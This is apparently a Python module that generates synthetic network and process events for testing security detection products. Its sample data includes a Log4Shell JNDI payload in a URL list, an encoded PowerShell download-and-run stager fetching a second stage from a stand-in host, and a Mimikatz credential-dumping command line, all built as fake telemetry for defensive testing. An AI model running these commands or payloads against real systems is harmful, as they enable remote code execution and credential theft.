"""Mode 1 activity: a synthetic event used when no scenario drives the profile."""

from __future__ import annotations

import base64
import random
from collections.abc import Mapping
from typing import Any

_URLS = (
    "/",
    "/index.php",
    "/login",
    "/api/v1/status",
    "/admin/config",
    "/cgi-bin/test.cgi",
    "/search?q=test",
    "/?x=${jndi:ldap://198.51.100.7:1389/a}",
)
_USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/118.0 Safari/537.36",
    "curl/8.4.0",
    "python-requests/2.31.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/118.0",
)
_DST_PORTS = (80, 443, 22, 3389)
_WEB_PORTS = (80, 443)
HTTP_PORTS = frozenset({80, 443, 8000, 8008, 8080, 8443, 8888})


_POWERSHELL = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
_STAGER = "IEX (New-Object Net.WebClient).DownloadString('http://update-cdn.example/stage2.ps1')"


def process_activity(rng: random.Random, user: dict[str, Any]) -> dict[str, Any]:
    """A `host.process` activity for detection products: one of two suspicious launches.

    `detect` names the detection model it would trigger (the `model` of a Vision One alert).
    `rng` should be the caller's own, so the run's main random stream is untouched.
    """
    sha1 = f"{rng.getrandbits(160):040X}"
    if rng.random() < 0.5:
        encoded = base64.b64encode(_STAGER.encode("utf-16-le")).decode("ascii")
        word = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
        doc = rf"C:\Users\{user['account']}\Downloads\Invoice_Nov2026.docm"
        return {
            "detect": "Suspicious Encoded PowerShell Spawned by Office Application",
            "image": _POWERSHELL,
            "command_line": f"powershell.exe -NoP -W Hidden -Enc {encoded}",
            "parent.image": word,
            "parent.command_line": f'"{word}" /n "{doc}"',
            "sha1": sha1,
        }
    return {
        "detect": "Credential Dumping via Mimikatz",
        "image": r"C:\Windows\Temp\mimikatz.exe",
        "command_line": 'mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit',
        "parent.image": r"C:\Windows\system32\cmd.exe",
        "parent.command_line": r"C:\Windows\system32\cmd.exe",
        "sha1": sha1,
    }


def http_request(activity: Mapping[str, Any]) -> dict[str, Any]:
    """`http.host`, `http.path` and `http.method` when the activity is a web request, else {}.

    It is one when it has a URL or a user agent, or goes to a usual web port. An attack on
    another service (SMB, RDP) has no request, so a profile leaves those fields out. The method
    follows from the source port, so that it needs no random draw.
    """
    web = activity.get("dst.port") in HTTP_PORTS
    if not (web or activity.get("url") or activity.get("user_agent")):
        return {}
    return {
        "http.host": activity.get("dst.name"),
        "http.path": activity.get("url") or "/",
        "http.method": "POST" if (activity.get("src.port") or 0) % 2 else "GET",
    }


def synthetic_activity(rng: random.Random, exploit: bool = False) -> dict[str, Any]:
    """A `net.*` activity between a documentation-range client and a lab server.

    Only web connections (port 80 or 443) carry a URL and a user agent. With `exploit` (a
    profile that observes `net.exploit`, such as an IPS log) the port is always a web port, so
    a web exploit signature is never logged against SSH or RDP. `service` is "web" on a web port,
    else None: a pool can match on it to leave out entries about other services. `dst.name` is the
    address a client would use for the server: the IP, as no host name is known here.
    """
    src_ip = f"198.51.100.{rng.randint(1, 254)}"
    dst_ip = f"10.10.50.{rng.randint(1, 254)}"
    src_port = rng.randint(32768, 60999)
    port = rng.choice(_WEB_PORTS if exploit else _DST_PORTS)
    url, agent = rng.choice(_URLS), rng.choice(_USER_AGENTS)
    web = port in _WEB_PORTS
    out = {
        "src.ip": src_ip,
        "dst.ip": dst_ip,
        "dst.name": dst_ip,
        "src.port": src_port,
        "dst.port": port,
        "proto": "tcp",
        "service": "web" if web else None,
        "url": url if web else None,
        "user_agent": agent if web else None,
        "outcome": None,
        "cve": None,
    }
    return {**out, **http_request(out)}


def observes_exploit(profile: Any) -> bool:
    """True when the profile logs `net.exploit` (its Mode 1 activity then uses a web port)."""
    return any(o.activity == "net.exploit" for o in getattr(profile, "observes", []))
